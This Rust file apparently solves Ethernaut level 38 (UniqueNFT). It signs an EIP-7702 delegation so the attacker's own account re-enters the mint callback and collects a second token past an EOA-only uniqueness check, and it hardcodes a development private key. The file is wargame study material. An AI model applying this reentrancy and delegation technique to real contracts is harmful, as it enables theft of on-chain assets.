//! Ethernaut 38 — UniqueNFT.
//!
//! Goal: the offender account itself must hold more than one token.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/UniqueNFT.sol

use alloy::{
    consensus::{SignableTransaction, TxEip7702},
    eips::eip2718::Encodable2718,
    eips::eip7702::{Authorization, SignedAuthorization},
    network::TxSignerSync,
    primitives::{Bytes, U256},
    providers::Provider,
    signers::{SignerSync, local::PrivateKeySigner},
    sol_types::{SolCall, SolValue},
};
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl38_unique_nft::*;

alloy::sol!(
    #[sol(rpc)]
    UniqueNFTDelegate,
    "out/UniqueNFTDelegate.sol/UniqueNFTDelegate.json"
);

/// The offender role's well-known development key.
const OFFENDER_KEY: &str =
    "0x2a871d0798f97d79848a013d4936a73bf4cc922c825d33c1cf7073dff6d409c6";

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let signer: PrivateKeySigner = OFFENDER_KEY.parse()?;
        let delegate = UniqueNFTDelegate::deploy(provider.clone()).await?;

        // One transaction does everything: it delegates the account to the
        // helper and then, as the account, asks the level for a token. The
        // level calls back before minting; the callback starts a second
        // mint while the balance is still zero.
        let chain_id = provider.get_chain_id().await?;
        let nonce = provider.get_transaction_count(offender.address()).await?;

        let authorization = Authorization {
            chain_id: U256::from(chain_id),
            address: (*delegate.address()).into(),
            nonce,
        };

        let signature =
            signer.sign_hash_sync(&authorization.signature_hash())?;

        let signed_authorization = SignedAuthorization::new_unchecked(
            authorization,
            u8::from(signature.v()),
            signature.r(),
            signature.s(),
        );

        let mint = UniqueNFT::mintNFTEOACall {}.abi_encode();
        let input =
            (target.address, U256::ZERO, Bytes::from(mint)).abi_encode_params();

        let mut tx = TxEip7702 {
            chain_id,
            nonce,
            gas_limit: 3_000_000,
            max_fee_per_gas: 2_000_000_000,
            max_priority_fee_per_gas: 1_000_000_000,
            to: offender.address().into(),
            value: U256::ZERO,
            access_list: Default::default(),
            authorization_list: vec![signed_authorization],
            input: Bytes::from(input),
        };

        let tx_signature = signer.sign_transaction_sync(&mut tx)?;
        let raw = tx.into_signed(tx_signature).encoded_2718();

        provider.send_raw_transaction(&raw).await?.get_receipt().await?;
        Ok(())
    }
}
